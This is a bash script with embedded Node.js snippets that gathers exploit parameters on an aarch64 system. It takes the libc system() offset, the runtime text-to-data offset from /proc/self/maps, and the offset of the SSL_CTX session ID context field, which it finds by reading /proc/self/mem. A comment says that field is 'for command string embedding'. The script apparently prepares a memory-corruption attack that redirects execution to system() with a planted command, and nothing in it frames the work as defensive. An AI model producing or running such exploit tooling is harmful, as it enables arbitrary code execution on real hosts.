#!/bin/bash
set -ex
LIBC="/lib/aarch64-linux-gnu/libc.so.6"
[ -f "$LIBC" ] || LIBC=$(find /lib /usr/lib -name 'libc.so.6' -type f 2>/dev/null | head -1)
echo "libc: $LIBC" >&2

SYSTEM_OFF=$(nm -D "$LIBC" | awk '/[TW] system[@$]/{print "0x"$1; exit}')
echo "system: $SYSTEM_OFF" >&2

# Get LOAD segment vaddrs — use -W for wide output
readelf -lW "$LIBC" > /tmp/readelf.txt
cat /tmp/readelf.txt | grep LOAD >&2

# Text: the LOAD with Execute flag
TEXT_VADDR=$(grep LOAD /tmp/readelf.txt | grep ' R E\|R.E' | head -1 | awk '{print $3}')
# Data: the LOAD with Write flag but no Execute
DATA_VADDR=$(grep LOAD /tmp/readelf.txt | grep 'RW\b\|RW ' | head -1 | awk '{print $3}')

echo "text: $TEXT_VADDR  data: $DATA_VADDR" >&2

# Compute runtime .text-to-.data offset from an actual running process
# (ELF vaddrs differ from runtime mmap layout due to alignment/RELRO)
DATA_OFF=$(node -e "
  const maps = require('fs').readFileSync('/proc/self/maps','utf8');
  let text, data;
  for (const l of maps.split('\n')) {
    if (l.includes('libc') && l.includes('r-xp') && !text) text = l.split('-')[0];
    if (l.includes('libc') && l.includes('rw-p') && !data) data = l.split('-')[0];
  }
  console.log('0x'+(BigInt('0x'+data)-BigInt('0x'+text)).toString(16));
")
echo "data_offset (runtime): $DATA_OFF" >&2

# Find sid_ctx offset within SSL_CTX (for command string embedding)
SID_CTX_OFF=$(node -e "
  const tls = require('tls');
  const fs = require('fs');
  const util = require('util');
  const MAGIC = 'FINDME_SID_CTX_MAGIC_XYZ';
  const ctx = tls.createSecureContext({sessionIdContext: MAGIC});
  const desc = Object.getOwnPropertyDescriptor(Object.getPrototypeOf(ctx.context), '_external');
  const ext = desc.get.call(ctx.context);
  const m = util.inspect(ext).match(/External:\s*([0-9a-f]+)/i);
  const addr = parseInt(m[1], 16);
  const memFd = fs.openSync('/proc/self/mem', 'r');
  const buf = Buffer.alloc(8192);
  fs.readSync(memFd, buf, 0, buf.length, addr);
  fs.closeSync(memFd);
  const idx = buf.indexOf(MAGIC);
  if (idx === -1) { console.error('sid_ctx not found'); process.exit(1); }
  console.log('0x' + idx.toString(16));
")
echo "sid_ctx_offset: $SID_CTX_OFF" >&2

echo "{\"system\": \"$SYSTEM_OFF\", \"data_offset\": \"$DATA_OFF\", \"sid_ctx_offset\": \"$SID_CTX_OFF\"}"
